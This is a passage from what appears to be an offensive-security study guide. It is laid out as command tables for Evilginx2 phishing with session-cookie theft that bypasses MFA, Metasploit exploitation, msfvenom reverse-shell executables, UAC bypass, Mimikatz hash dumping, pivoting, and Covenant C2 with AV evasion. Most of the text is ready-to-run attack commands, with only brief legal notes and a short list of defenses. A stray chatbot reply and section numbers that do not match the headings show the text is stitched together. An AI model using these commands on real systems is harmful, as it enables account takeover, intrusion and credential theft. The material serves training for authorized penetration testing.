| ----------------------------------------------- | ---------------------------- | --------------------- | ----------------------------------- |
| `sudo cp ./bin/evilginx /usr/local/bin/`        | Copy binary to system path    | Kali Linux (Attacker) | Evilginx global installation                 |
| `sudo chmod +x /usr/local/bin/evilginx`         | Grant execute access            | Kali Linux (Attacker) | Make the binary executable               |
| `sudo mkdir -p /etc/evilginx /var/lib/evilginx` | Create configuration directories | Kali Linux (Attacker) | Build the required paths for the data |

---

### 15.2.4 Launching Evilginx2

| Command         | Description                      | Machine/server            | Purpose                                                               |
| --------------- | ---------------------------- | --------------------- | ----------------------------------------------------------------- |
| `sudo evilginx` | Run Evilginx with root access | Kali Linux (Attacker) | Launch the tool (requires root access to bind ports 53 and 443) |

**Note:** Ports below 1024 require root access. Evilginx uses port 443 (HTTPS) and 53 (DNS).

---

### 15.2.5 Initial Configuration (Inside Evilginx Console)

| Command                               | Description          | The environment           | Purpose                                                    |
| ------------------------------------- | ---------------- | -------------- | ------------------------------------------------------ |
| `config domain login.your-domain.com` | Set the base domain | Evilginx console | Specify the main domain of the campaign                             |
| `config ip 1.2.3.4`                   | Set server IP    | Evilginx console | Specify the public IP of the server (must be replaced with the real IP) |

**Important note:** `1.2.3.4` is just a placeholder. It should be replaced with the actual public IP of your VPS or server.

---

### 15.2.6 Phishlet Configuration

| Command             | Description                       | The environment           | Purpose                                    |
| ------------------- | ----------------------------- | -------------- | -------------------------------------- |
| `phishing add o365` | Add Phishlet Office365 | Evilginx console | Activation of the phishing template (compatible with Zoom) |

**Description:**
- **Phishlet:** YAML configuration files that define how Evilginx works for a specific service
- `o365`: Office365 template that also works with Zoom (both use Azure AD)

---

### 15.2.7 Lure Creation and Configuration

| Command             | Description                | The environment           | Purpose                              |
| ------------------- | ---------------------- | -------------- | -------------------------------- |
| `lures create o365` | Create a new lure | Evilginx console | Creating a unique URL for the victim |
| `lures edit 0`      | Bait edit #0    | Evilginx console | Set bait parameters            |

**Adjustable parameters in the editor:**

| Parameter      | Sample amount                  | Description                |
| -------------- | ---------------------------- | ---------------------- |
| `phish_host`   | `zoom.login.your-domain.com` | Phishing subdomain        |
| `redirect_url` | `https://zoom.us/profile`    | Real address after login |

---

### 15.2.8 SSL Certificate Management

| Command                                      | Description                       | The environment           | Purpose                                |
| -------------------------------------------- | ----------------------------- | -------------- | ---------------------------------- |
| `certificates auto`                          | Enable automatic receipt of certificate | Evilginx console | Let's Encrypt automation            |
| `certificates issue *.login.your-domain.com` | Issuance of wildcard certificate           | Evilginx console | Get SSL certificate for subdomains |

**Note:** The wildcard certificate (`*.`) allows the use of any subdomain.

---

### 15.2.9 Attack Execution and Data Collection

| Command           | Description                      | The environment           | Purpose                         |
| ----------------- | ---------------------------- | -------------- | --------------------------- |
| `lures get-url 0` | Get the bait URL              | Evilginx console | Display the link sent to the victim |
| `sessions`        | Show all sessions         | Evilginx console | List of victims               |
| `sessions 1`      | Show details of session number 1 | Evilginx console | View cookies and tokens    |

---



#### 15.2.9.1 a) localhost with hosts file (limited local test)

| Command                       | Description                     | Machine/server            | Purpose                           |
| ----------------------------- | --------------------------- | --------------------- | ----------------------------- |
| `sudo nano /etc/hosts`        | Edit the hosts file           | Kali Linux (Attacker) | Change local DNS                |
| `127.0.0.1 zoom.phantest.com` | (content added to hosts) | -                     | Redirect the domain to localhost |
| `config domain phantest.com`  | (on Evilginx console)         | Evilginx console        | Local domain setting              |
| `config ip 127.0.0.1`         | (on Evilginx console)         | Evilginx console        | Local IP setting                 |

**Restriction:** Can only be tested on the same system.

---

#### 15.2.9.2 b) Using DuckDNS (temporary free domain)

**Steps:**
1. Register at [duckdns.org](https://duckdns.org) with a GitHub account
2. Select subdomain (eg `myzoom.duckdns.org`)
3. Enter the server's public IP in the DuckDNS panel

| Command                            | Description             | The environment           | Purpose                     |
| ---------------------------------- | ------------------- | -------------- | ----------------------- |
| `config domain myzoom.duckdns.org` | DuckDNS domain setup | Evilginx console | Free domain usage |
| `config ip <IP-server>`              | Set server IP       | Evilginx console | Connecting the domain to the server     |

---

## 15.3 Summary table of Evilginx2 commands

| Section | Number of commands | Type |
|-----|--------------|-----|
| 11.5.1 | 5 | operating system |
| 11.5.2 | 3 | operating system |
| 11.5.3 | 3 | operating system |
| 11.5.4 | 1 | operating system |
| 11.5.5-11.5.9 | 8 | Evilginx console |
| 11.5.10 | 4 | Local test |
| **Total** | **24 commands** | |

---

## 15.4 The difference between Evilginx2 and the simple clone method (site cloning section)

| Feature | Simple clone method (11.3) | Evilginx2 (11.5) |
|-------|---------------------|------------------|
| **type of attack** | Static Clone | MITM Proxy |
| **MFA Bypass** | ❌ No (requires prompt bombing) | Yes (real-time relay) |
| **Session Hijacking** | ❌ Credit card only | ✅ Cookie and full session |
| **diagnosis** | easier | Harder (real URL) |
| **complexity** | down | up |
| **requires domain** | optional | essential |
| **SSL Certificate** | Self-signed or optional | Let's Encrypt (valid) |

---

## 15.5 Security and ethical tips

| Tip | Description |
|------|---------|
| **IP Forwarding** | Only required for Evilginx to function properly |
| **Port 53/443** | Requires root access due to low ports |
| **Let's Encrypt** | It has a rate limit (5 requests per week for one domain) |
| **DuckDNS** | Good for testing but not professional for actual operation |
| **Legal Warning** | Use without written permission from actual victims is illegal |



## 15.6 Now a very general checklist (the one you were looking for)

### 15.6.1 External Resources - the most important

Anything that still connects to the **internet / main domain**.

Generally includes:

- `<script src="https://...">`

- `<link href="https://...">`

- `<img src="https://...">`

- Fonts

- JS/CSS files from CDN


Why is it important?

- Your page is still talking to the real server

- Causes an error, warning, or unexpected behavior

- It is usually troublesome in the lab


---

### 15.6.2 Client-side security codes

such as:

- CSRF protection

- Anti-bot

- Integrity check

- Scripts that check "where this page is executed"


What are their signs?

- alert comes

- The page is blocked

- Or you see strange behavior


---

### 15.6.3 Dynamic Codes (Dynamic Content)

Indications:

- `<div id="app"></div>`

- Large JS files with names like:

    - bundle

    - vendor

    - app.js


It means:

- HTML is just a skeleton

- Content is generated with JavaScript

- When you clone, these parts are **either empty or corrupted**


---

### 15.6.4 Backend dependent forms and behaviors

Things like:

- Login form

- submit

- POST requests

- API calls


Why do they have problems?

- There is no main backend

- Endpoints are not working

- The loading page remains or nothing happens


---

### 15.6.5 Links and paths (URLs / Paths)

For example:

- Links to `/signin` or `/api/...`

- Paths that make sense on the main server


📌 Result:

- 404

- Wrong redirect

- Incomplete page


---

### 15.6.6 CSS and Layout depend on the main structure

Indications:

- Move logo

- Strange sizes

- Parts disappear


Reason:

- The HTML has changed

- But CSS still expects the old structure


---


## 15.7 Advanced phishing techniques and AiTM

| Technique | Explanation | Token/tool |
|---|---|---|
| URL Shortener | Hiding the actual domain in the short link | bit.ly, t.co, custom short domain |
| Open Redirect | Valid organization link + `?next=https://evil.com` | `/login?redirect=`, `/out?url=` |
| Homograph / IDN | Domain with similar letters (Cyrillic `а` instead of `a`) | `xn--` in punycode |
| Typosquatting | `micros0ft.com`, `corp-login.com` | Similar domain registration |
| Browser-in-the-Browser | Fake login window inside the page | iframe/HTML+CSS, load URL in fake window |
| MFA Fatigue | Sending push repeatedly until the user approves | Authenticator Push |
| AiTM (Evilginx) | Real login proxy + session cookie theft | Same domain, valid certificate |
| QR Code | Redirect to malicious link without URL filter | QR image in email/PDF |
| Calendar/Share Invite | Invite calendar/file with malicious link | Google Calendar/SharePoint |

```text
# Campaign checklist (within the allowed range and with customer approval)
□ Look-alike domain with valid TLS certificate
□ Email format according to the style of the organization (signature, logo, tone)
□ Clear pretext: password reset, fund quota, invoice, meeting invitation
□ Cloned landing page with input validation
□ Credential registration + session cookie (in AiTM)
□ Final Redirect to the real site to avoid doubt
□ Report output: click rate, entry rate, time
□ Clear domain/files after completion
```

```bash
# Evilginx — operational tips
# 1. suitable phishlet (office365 / google / okta)
phishlets
phishlets hostname o365 login.corp-login.com
phishlets enable o365
# 2. Dedicated lure for each victim
lures create o365
lures edit 0 redirect_url https://portal.office.com
lures get-url 0
# 3. View sessions and cookies
sessions
sessions <id>
```

```text
# Defenses (for Remediation Report)
- Phishing-resistant MFA (FIDO2/Passkey) instead of Push/OTP
- Conditional Access + Device Compliance
- Strict DMARC/SPF/DKIM + Block look-alike domains
- User training with periodic simulation
- Limiting the session token (Token Binding / Continuous Access Evaluation)
```

**NOTE:** In real phishing, written permission is required for the domain, content and target group; Other than that, practice only in the demo environment.


# 16. Metasploit and C2 Frameworks

## 16.1 The Metasploit Framework

### 16.1.1 Setup and Work with MSF

**Scenario:** Initial setup of Metasploit and preparation of PostgreSQL database to store scan results and target information.

| Command                            | Explain                                                              | Machine/server               |
| ---------------------------------- | -------------------------------------------------------------------- | ---------------------------- |
| `sudo msfdb init`                  | Create and initialize MSF database, 'msf' user, and configuration files | Kali Linux (Attacker)        |
| `sudo systemctl enable postgresql` | Enable the PostgreSQL service to start automatically on boot                   | Kali Linux (Attacker)        |
| `sudo msfconsole`                  | Launch the Metasploit command line interface                                  | Kali Linux (Attacker)        |
| `sudo msfconsole -q`               | Launch MSF without displaying banner and version information                         | Kali Linux (Attacker)        |
| `db_status`                        | Checking the connection status to the database                                     | MSF Console                  |
| `help`                             | Display a list of all commands available in MSF                                 | MSF Console                  |
| `workspace`                        | Display the list of available workspaces                            | MSF Console                  |
| `workspace -a workspace1`              | Create a new workspace named 'workspace1'                                 | MSF Console                  |
| `db_nmap -A 10.10.10.10`        | Run Nmap from within MSF and automatically save the results to the database           | MSF Console (Target: BRUTE2) |
| `hosts`                            | Display all discovered hosts in the database                         | MSF Console                  |
| `services`                         | Display all discovered services                                         | MSF Console                  |
| `services -p 8000`                 | Filter and show port 8000 services                                    | MSF Console                  |
| `show -h`                          | Display the help of the show command and module categories                       | MSF Console                  |

---

#### 16.1.1.1 Auxiliary Modules

**Scenario:** Using auxiliary modules for SMB version counting and SSH dictionary attack.

**Problem:** Need to identify target SMB version and perform brute-force attack against SSH.

**Solution:** Use auxiliary/scanner/smb/smb_version and auxiliary/scanner/ssh/ssh_login modules.

| Command                                             | Explain                                                                  | Machine/server |
| --------------------------------------------------- | ------------------------------------------------------------------------ | -------------- |
| `show auxiliary`                                    | Display the list of all auxiliary modules                                           | MSF Console    |
| `search type:auxiliary smb`                         | Search for helper modules related to SMB                                       | MSF Console    |
| `use 56` or `use auxiliary/scanner/smb/smb_version` | Enable the SMB version detection module                                         | MSF Console    |
| `info`                                              | Display the complete information of the active module                                            | MSF Console    |
| `show options`                                      | Show customizable module options                                         | MSF Console    |
| `show missing`                                      | Display required options that have no value                                    | MSF Console    |
| `set RHOSTS 10.10.10.10`                         | Manually set the target IP                                                        | MSF Console    |
| `unset RHOSTS`                                      | Remove the RHOSTS set value                                               | MSF Console    |
| `services -p 445 --rhosts`                          | Auto-adjust RHOSTS based on database results (hosts with open port 445) | MSF Console    |
| `run`                                               | Running the active module                                                         | MSF Console    |
| `vulns`                                             | Display vulnerabilities detected by MSF                                | MSF Console    |
| `search type:auxiliary ssh`                         | Search for SSH helper modules                                                | MSF Console    |
| `use 15` or `use auxiliary/scanner/ssh/ssh_login`   | Activating the SSH brute-force module                                          | MSF Console    |
| `set PASS_FILE /usr/share/wordlists/rockyou.txt`    | Set password dictionary file                                               | MSF Console    |
| `set USERNAME user`                               | Set username for attack                                               | MSF Console    |
| `set RHOSTS 10.10.10.10`                         | Set the SSH target IP                                                         | MSF Console    |
| `set RPORT 2222`                                    | Non-standard SSH port setting                                              | MSF Console    |
| `creds`                                             | Display the credentials stored in the database                            | MSF Console    |

**IMPORTANT NOTE:** MSF automatically opens a session and stores valid credentials in the database.

---

#### 16.1.1.2 Exploit Modules

**Scenario:** Exploitation of Apache Vulnerability 2.4.49 (CVE-2021-42013) for remote access.

**Problem:** The target has Apache 2.4.49 vulnerable and we need shell access.

**Solution:** Use exploit/multi/http/apache_normalize_path_rce module with appropriate payload.

| Command                                                       | Explain                                                                 | Machine/server |
| ------------------------------------------------------------- | ----------------------------------------------------------------------- | -------------- |
| `workspace -a exploits`                                       | Creating a new workspace for the operation department                               | MSF Console    |
| `search Apache 2.4.49`                                        | Search for modules related to Apache 2.4.49                                 | MSF Console    |
| `use 0` or `use exploit/multi/http/apache_normalize_path_rce` | Activation of the exploitation module                                             | MSF Console    |
| `info`                                                        | Display module information including side effects, stability, reliability and targets | MSF Console    |
| `show options`                                                | Show module and payload options                                         | MSF Console    |
| `set payload linux/x64/shell_reverse_tcp`                     | Reverse shell non-phased payload setup                                 | MSF Console    |
| `set SSL false`                                               | Disable SSL (target is on port 80)                                  | MSF Console    |
| `set RPORT 80`                                                | Set standard HTTP port                                               | MSF Console    |
| `set RHOSTS 10.10.10.10`                                    | Setting the target IP (WEB18)                                                    | MSF Console    |
| `run`                                                         | Run exploit and get shell                                        | MSF Console    |
| `^Z`                                                          | Send session to background                                               | MSF Console    |
| `sessions -l`                                                 | List of active sessions                                                   | MSF Console    |
| `sessions -i 2`                                               | Interaction with session number 2                                                | MSF Console    |
| `sessions -k 2`                                               | Close session number 2                                                    | MSF Console    |
| `run -j`                                                      | Running the exploit as a job in the background                              | MSF Console    |

---


#### 16.1.1.3 Staged vs Non-Staged Payloads

**Scenario:** Comparison of staged and non-staged payloads and understanding their differences in space limitation conditions.

**Problem:** In some exploits, there is a space limit for shellcode and the payload must be small.

**Solution:** Using a staged payload that is sent in two parts.

| Command                                                       | Explain                               | Machine/server |
| ------------------------------------------------------------- | ------------------------------------- | -------------- |
| `show payloads`                                               | Show payloads compatible with the active module | MSF Console    |
| `set payload 15` or `set payload linux/x64/shell/reverse_tcp` | Set payload in stages (with / in name)  | MSF Console    |
| `run`                                                         | Execution of exploitation with staged payload | MSF Console    |

**KEY NOTE:** The character `/` in the payload name indicates phasing (eg `shell/reverse_tcp` is phasing while `shell_reverse_tcp` is non-phasing).

---

#### 16.1.1.4 Meterpreter Payload

**Scenario:** Using advanced Meterpreter payload with extensive post-exploitation capabilities.

**Problem:** The need for a payload with advanced capabilities such as file transfer, encryption, and better session management.

**Solution:** Using Meterpreter payload with extensible and encrypted capabilities.

| Command                                                               | Explain                           | Machine/server |
| --------------------------------------------------------------------- | --------------------------------- | -------------- |
| `show payloads`                                                       | Display compatible payloads           | MSF Console    |
| `set payload 11` or `set payload linux/x64/meterpreter_reverse_tcp`   | TCP non-phased Meterpreter setting | MSF Console    |
| `help`                                                                | Show Meterpreter commands         | Meterpreter    |
| `sysinfo`                                                             | Display target system information           | Meterpreter    |
| `getuid`                                                              | Show current user                  | Meterpreter    |
| `shell`                                                               | Open the operating system shell         | Meterpreter    |
| `^Z`                                                                  | Send channel to background         | Meterpreter    |
| `channel -l`                                                          | List of active channels             | Meterpreter    |
| `channel -i 1`                                                        | Interaction with channel number 1          | Meterpreter    |
| `lpwd`                                                                | Show local directory (Kali)       | Meterpreter    |
| `lcd /home/kali/Downloads`                                            | Change local directory              | Meterpreter    |
| `download /etc/passwd`                                                | Download the file from the target to Kali        | Meterpreter    |
| `lcat /home/kali/Downloads/passwd`                                    | Display local file content            | Meterpreter    |
| `upload /usr/bin/unix-privesc-check /tmp/`                            | Upload the file to the target                 | Meterpreter    |
| `ls /tmp`                                                             | List of files in target               | Meterpreter    |
| `set payload 10` or `set payload linux/x64/meterpreter_reverse_https` | Setting Meterpreter HTTPS           | MSF Console    |
| Type           | Explanation                            |
| ------------- | -------------------------------- |
| reverse_tcp   | Direct TCP connection                |
| reverse_https | Communication via HTTPS (encrypted) |

**Note:** Meterpreter encrypts HTTPS traffic and is more suitable for bypassing IDS/IPS.

---

#### 16.1.1.5 Executable Payloads

**Scenario:** Creating executable files containing payload for client-side attacks.

**Problem:** The need for payload in the form of an executable file to run on the target system.

**Solution:** Using msfvenom to generate executable files with different payloads.

| Order | Explanation | Machine/server |
|-------|-------|-----------|
| `msfvenom -l payloads --platform windows --arch x64` | List of Windows 64-bit payloads | Kali Linux |
| `msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.10.10 LPORT=443 -f exe -o nonstaged.exe` | Create exe file with non-step reverse shell | Kali Linux |
| `msfvenom -p windows/x64/shell/reverse_tcp LHOST=10.10.10.10 LPORT=443 -f exe -o staged.exe` | Create exe file with reverse shell step by step | Kali Linux |
| `nc -nvlp 443` | Setting up the Netcat listener | Kali Linux |
| `python3 -m http.server 80` | Setting up a web server for file transfer | Kali Linux |
| `iwr -uri http://10.10.10.10/nonstaged.exe -Outfile nonstaged.exe` | Download the file on the target (PowerShell) | BRUTE2 (Target) |
| `.\nonstaged.exe` | Run the file on the target | BRUTE2 (Target) |
| `use multi/handler` | MSF multipurpose handler activation | MSF Console |
| `set payload windows/x64/shell/reverse_tcp` | Set payload to receive staged payload | MSF Console |
| `set LHOST 10.10.10.10` | Set listener IP | MSF Console |
| `set LPORT 443` | Setting the listening port | MSF Console |
| `run` | Execution of the handler | MSF Console |
| `run -j` | Running the handler as a background job | MSF Console |
| `jobs` | Show active jobs | MSF Console |

**Note:** multi/handler must be used for staged payload, Netcat does not work.

---


#### 16.1.1.6 Core Meterpreter Post-Exploitation Features

**Scenario:** Using Meterpreter's post-exploitation capabilities on a Windows system.

**Problem:** Need to collect information, upgrade access level, and maintain access.

**Solution:** Use built-in Meterpreter commands such as idletime, getsystem, and migrate.

| Command                                                                                             | Explain                          | Machine/server  |
| --------------------------------------------------------------------------------------------------- | -------------------------------- | --------------- |
| `msfvenom -p windows/x64/meterpreter_reverse_https LHOST=10.10.10.10 LPORT=443 -f exe -o met.exe` | Create Meterpreter HTTPS file     | Kali Linux      |
| `set payload windows/x64/meterpreter_reverse_https`                                                 | Setting the payload in the handler         | MSF Console     |
| `set LPORT 443`                                                                                     | Port setting                       | MSF Console     |
| `run`                                                                                               | Execution of the handler                    | MSF Console     |
| `nc 10.10.10.10 4444`                                                                            | Connect to an existing bind shell        | Kali Linux      |
| `powershell`                                                                                        | Open PowerShell in the shell     | ITWK01 (Target) |
| `iwr -uri http://10.10.10.10/met.exe -Outfile met.exe`                                            | Download the Meterpreter file          | ITWK01 (Target) |
| `.\met.exe`                                                                                         | Running the Meterpreter file           | ITWK01 (Target) |
| `idletime`                                                                                          | Display the user's idle time      | Meterpreter     |
| `shell`                                                                                             | Open cmd.exe                 | Meterpreter     |
| `whoami /priv`                                                                                      | Show user privileges         | ITWK01 (Target) |
| `getuid`                                                                                            | Show current user                 | Meterpreter     |
| `getsystem`                                                                                         | Automatic attempt to upgrade to SYSTEM | Meterpreter     |
| `ps`                                                                                                | Display the list of processes             | Meterpreter     |
| `migrate 8052`                                                                                      | Migration to the OneDrive.exe process    | Meterpreter     |
| `execute -H -f notepad`                                                                             | Run Notepad in the background        | Meterpreter     |
| `migrate 2720`                                                                                      | Migrate to the new Notepad process    | Meterpreter     |

---

#### 16.1.1.7 Post-Exploitation Modules

**Scenario:** Using post-exploitation modules to bypass UAC and extract credentials.

**Problem:** The user is in the administrators group, but UAC prevents administrative operations.

**Solution:** Using bypassuac_sdclt module and Kiwi plugin to extract hashes.

| Command                                     | Explain                                     | Machine/server  |
| ------------------------------------------- | ------------------------------------------- | --------------- |
| `getsystem`                                 | Upgrade to SYSTEM                             | Meterpreter     |
| `ps`                                        | Show processes                             | Meterpreter     |
| `migrate 8044`                              | Migrate to OneDrive.exe                      | Meterpreter     |
| `getuid`                                    | Show current user                            | Meterpreter     |
| `shell`                                     | Open the shell                              | Meterpreter     |
| `powershell -ep bypass`                     | Run PowerShell with bypass execution policy | ITWK01 (Target) |
| `Import-Module NtObjectManager`             | Import the NtObjectManager module             | ITWK01 (Target) |
| `Get-NtTokenIntegrityLevel`                 | Show integrity level (Medium)                 | ITWK01 (Target) |
| `bg`                                        | Send session to background                   | Meterpreter     |
| `search UAC`                                | Search for UAC bypass modules                 | MSF Console     |
| `use exploit/windows/local/bypassuac_sdclt` | Activation of the UAC bypass module                  | MSF Console     |
| `set SESSION 9`                             | Setting the target session                           | MSF Console     |
| `set LHOST 10.10.10.10`                   | IP setting                                    | MSF Console     |
| `run`                                       | Run UAC bypass module                      | MSF Console     |
| `Get-NtTokenIntegrityLevel`                 | Checking the new integration level (High)              | ITWK01 (Target) |
| `load kiwi`                                 | Loading the Mimikatz plugin                    | Meterpreter     |
| `help`                                      | Show Kiwi commands                          | Meterpreter     |
| `creds_msv`                                 | Extract LM/NTLM hashes                      | Meterpreter     |

---

#### 16.1.1.8 Pivoting with Metasploit

**Scenario:** Using the offline system as a bridge to access the internal network.

**Problem:** The second target is on the internal network (172.16.5.0/24) and is not directly accessible from Kali.

**Solution:** Set routing and use autoroute and socks_proxy for pivoting.

| Command                                              | Explain                                                      | Machine/server  |
| ---------------------------------------------------- | ------------------------------------------------------------ | --------------- |
| `ipconfig`                                           | Show network interfaces (two interfaces: 10.10.10.10 and 172.16.5.199) | ITWK01 (Target) |
| `bg`                                                 | Send session to background                                    | Meterpreter     |
| `route add 172.16.5.0/24 12`                         | Adding a route to the internal network through session 12                 | MSF Console     |
| `route print`                                        | Display the active routing table                                     | MSF Console     |
| `use auxiliary/scanner/portscan/tcp`                 | Enable the port scan module                                    | MSF Console     |
| `set RHOSTS 172.16.5.200`                            | Internal target IP setting                                           | MSF Console     |
| `set PORTS 445,3389`                                 | Set ports to scan                                     | MSF Console     |
| `run`                                                | Running a scan through pivot                                     | MSF Console     |
| `use exploit/windows/smb/psexec`                     | Activation of the psexec module                                       | MSF Console     |
| `set SMBUser luiza`                                  | Set username                                             | MSF Console     |
| `set SMBPass "BoccieDearAeroMeow1!"`                 | Set password                                                  | MSF Console     |
| `set RHOSTS 172.16.5.200`                            | Internal target IP setting                                           | MSF Console     |
| `set payload windows/x64/meterpreter/bind_tcp`       | Set payload bind (important for pivot)                          | MSF Console     |
| `set LPORT 8000`                                     | Set the bind port                                              | MSF Console     |
| `run`                                                | Run psexec to access ITWK02                           | MSF Console     |
| `route flush`                                        | Delete all paths                                              | MSF Console     |
| `use multi/manage/autoroute`                         | Autoroute module activation                                    | MSF Console     |
| `set session 12`                                     | Set session for autoroute                                 | MSF Console     |
| `run`                                                | Running autoroute (automatically adding routes)                       | MSF Console     |
| `use auxiliary/server/socks_proxy`                   | SOCKS proxy activation                                        | MSF Console     |
| `set SRVHOST 127.0.0.1`                              | Setting proxy listener IP                                     | MSF Console     |
| `set VERSION 5`                                      | Set SOCKS5 version                                            | MSF Console     |
| `run -j`                                             | Running a proxy in the background                                      | MSF Console     |
| `tail /etc/proxychains4.conf`                        | Check proxychains configuration                                   | Kali Linux      |
| `sudo proxychains xfreerdp /v:172.16.5.200 /u:luiza` | RDP connection through SOCKS proxy                                | Kali Linux      |
| `sessions -i 12`                                     | Back to session 12                                         | MSF Console     |
| `portfwd -h`                                         | Show portfwd help                                        | Meterpreter     |
| `portfwd add -l 3389 -p 3389 -r 172.16.5.200`        | Create local port forward                                      | Meterpreter     |
| `sudo xfreerdp /v:127.0.0.1 /u:luiza`                | RDP connection through port forward                               | Kali Linux      |

| Command                                              | Accurate application                                     | Manual equivalent (real)                                          | Test tip                                                          |
| ---------------------------------------------------- | ----------------------------------------------- | ----------------------------------------------------------- | ------------------------------------------------------------------ |
| `use auxiliary/scanner/portscan/tcp`                 | Port scanning on target through pivot              | `proxychains nmap -p 445,3389 172.16.5.200`                 | ⚠️ In the practical test, you usually use nmap + proxychains, not metasploit |
| `use exploit/windows/smb/psexec`                     | Running command on Windows with SMB (with credentials) | `impacket-psexec user:pass@IP` or `crackmapexec smb`        | ⭐ Very important — impacket is basic                                     |
| `set payload windows/x64/meterpreter/bind_tcp`       | Build bind shell (target listens)              | `nc -lvnp PORT` or payload with `msfvenom`                    | ⚠️ You must fully understand the difference between bind and reverse                           |
| `route add ...`                                      | Creating a route to the internal network                        | `ip route add` or tools like `sshuttle`                  | ⭐ Basic pivot                                                    |
| `route flush`                                        | Delete all routes                                 | `ip route flush`                                            | To reset the scenario                                                  |
| `use multi/manage/autoroute`                         | Auto find subnets                         | ❌ It's not handy → You have to analyze `ipconfig`/`route print` yourself | ⚠️ In the practical test, you have to do it manually                                     |
| `use auxiliary/server/socks_proxy`                   | Creating SOCKS proxy for pivot                     | `ssh -D 1080 user@pivot` or `chisel`                        | ⭐⭐ Very important                                                        |
| `tail /etc/proxychains4.conf`                        | See setting up proxychains                          | `nano /etc/proxychains4.conf`                               | You need to set socks5 correctly                                         |
| `sudo proxychains xfreerdp /v:172.16.5.200 /u:luiza` | RDP connection through proxy                         | `proxychains rdesktop`                                      | For GUI access                                                    |
| `portfwd add -l 3389 -p 3389 -r 172.16.5.200`        | port forwarding                                 | `ssh -L local:target:port` or `chisel`                      | ⭐ Simple alternative to pivot                                               |
| `xfreerdp /v:127.0.0.1`                              | Connect to forwarded port                         | the same                                                       | The concept of loopback is important                                                |

---


#### 16.1.1.9 Resource Scripts

**Scenario:** Automating listener startup using ready-made scripts.

**Problem:** The need to repeatedly launch the listener with the same settings.

**Solution:** Create a resource script file (.rc) to automatically execute commands.

**`listener.rc` file content:**
```
use exploit/multi/handler
set PAYLOAD windows/meterpreter_reverse_https
set LHOST 10.10.10.10
set LPORT 443
set AutoRunScript post/windows/manage/migrate
set ExitOnSession false
run -z -j
```

| Metasploit                                      | Exact meaning                              | Manual equivalent                                             |
| ----------------------------------------------- | -------------------------------------- | ------------------------------------------------------ |
| `use exploit/multi/handler`                     | Creating listener to get reverse shell | `rlwrap nc -lvnp 443`                                  |
| `set PAYLOAD windows/meterpreter_reverse_https` | Shell type (reverse HTTPS)                 | Build payload with `msfvenom` or PowerShell reverse shell |
| `set LHOST 10.10.10.10`                       | The attacker's IP                               | It is set in the payload                                |
| `set LPORT 443`                                 | Listening port                          | `nc -lvnp 443`                                         |
| `set AutoRunScript post/windows/manage/migrate` | Automatically migrate after connection            | `ps`<br>`migrate <PID>`                                |
| `set ExitOnSession false`                       | Do not close the listener after a connection      | ❌ Manually: you have to install some listeners or tmux                 |
| `run -z -j`                                     | Run in the background                     | `&` or use `tmux`                               |

| Order | Explanation | Machine/server |
|-------|-------|-----------|
| `sudo msfconsole -r listener.rc` | Running MSF with the resource script | Kali Linux |
| `iwr -uri http://10.10.10.10/met.exe -Outfile met.exe` | Download the file on the target | BRUTE2 (Target) |
| `.\met.exe` | Run the file | BRUTE2 (Target) |
| `ls -l /usr/share/metasploit-framework/scripts/resource` | Display available resource scripts | Kali Linux |

**Note:** Resource scripts can contain Ruby code and use `setg` for global settings.

---

## 16.2 Covenant C2 Framework
Yes, I can give full brochures for the other three frameworks as well. Let me first gather up-to-date information on Covenant, Cobalt Strike, and PowerShell Empire.
Based on the collected information, I will prepare the full brochure for three more frameworks:

Covenant is an open source Command and Control (C2) framework based on .NET Core designed for Red Team operations.
### 16.2.1 Setup and Installation

**Scenario:** Initial installation and setup of Covenant on Kali Linux.

**Problem:** Need to set up C2 infrastructure to manage access to target systems.

**Solution:** Install .NET Core SDK, clone repository and build Covenant.

| Order | Explanation | Machine/server |
|-------|-------|-----------|
| `git clone https://github.com/cobbr/Covenant` | Clone the Covenant repository | Kali Linux (Attacker) |
| `cd Covenant/Covenant` | Enter the project directory | Kali Linux (Attacker) |
| `dotnet build` | Build the project with .NET Core CLI | Kali Linux (Attacker) |
| `dotnet run` | Implementation of the Covenant | Kali Linux (Attacker) |
| `https://localhost:7443` | Access the Covenant web interface (default port 7443) | Browser |

**Note:** Covenant has a web user interface and, unlike Metasploit, does not need to learn CLI commands.

---

### 16.2.2 Creating Listeners and Launchers

**Scenario:** Creating a listener to receive connections from agents (Grunts) and creating a launcher to run on the target.

**Problem:** Need to create C2 communication channel and payload to run on the target system.

**Solution:** Configure HTTP listener and create Binary launcher.

| Command/Action | Explanation | Machine/server |
|-------------|-------|-----------|
| **Listeners → Create** | Create a new listener in the web interface | Covenant Web UI |
| **Name:** `HTTPListener` | Naming the listener | Covenant Web UI |
| **BindAddress:** `0.0.0.0` | Bind address | Covenant Web UI |
| **ConnectAddress:** `10.10.10.10` | Connection address for Grunts | Covenant Web UI |
| **UseSSL:** `false/true` | Enable/disable SSL | Covenant Web UI |
| **Launchers → Binary** | Select the type of binary launcher | Covenant Web UI |
| **Listener:** `HTTPListener` | Select the associated listener | Covenant Web UI |
| **Template:** `GruntHTTP` | Select the default template | Covenant Web UI |
| **Delay:** `5` | Interval between beacons (seconds) | Covenant Web UI |
| **Jitter:** `10` | Delay randomization percentage | Covenant Web UI |
| **Generate** | Launcher production | Covenant Web UI |
| **Download** | Download the payload file | Covenant Web UI |

**Note:** Delay and Jitter are used for evasion and noise reduction in the network.

---

### 16.2.3 Grunt Operations and Tasks

**Scenario:** Managing Grunt (agent) and executing various tasks on the target system.

**Problem:** The need to collect information, screenshot and extract credentials from the target system.

**Solution:** Using Covenant Task system to execute various commands.

| Command/Action | Explanation | Machine/server |
|-------------|-------|-----------|
| **Grunts** | Show list of connected Grunts | Covenant Web UI |
| **Interact** | Interact with the selected Grunt | Covenant Web UI |
| **Task → Screenshot** | Taking a screenshot from the desktop | Covenant Web UI |
| **Task → Mimikatz** | Running Mimikatz on Grunt | Covenant Web UI |
| **Command:** `sekurlsa::logonPasswords` | Mimikatz command to extract passwords | Covenant Web UI |
| **Task → Download** | Download the file from the target | Covenant Web UI |
| **File Path:** `C:\Users\Target\secret.txt` | File path to download | Covenant Web UI |
| **Taskings** | Display the history of tasks | Covenant Web UI |
| **Data → Credentials** | Display extracted credentials | Covenant Web UI |
| **Data → Downloads** | Show downloaded files | Covenant Web UI |

**Note:** Covenant dynamically recompiles the code and obfuscates it with ConfuserEx, which causes evasion from AV.

---

### 16.2.4 Advanced Features

| Ability | Explanation | Application |
|--------|-------|--------|
| **SharpSploit Integration** | Integration with SharpSploit library | Advanced post-exploitation |
| **Dynamic Compilation** | Dynamic compilation at runtime | Evasion of signature-based detection |
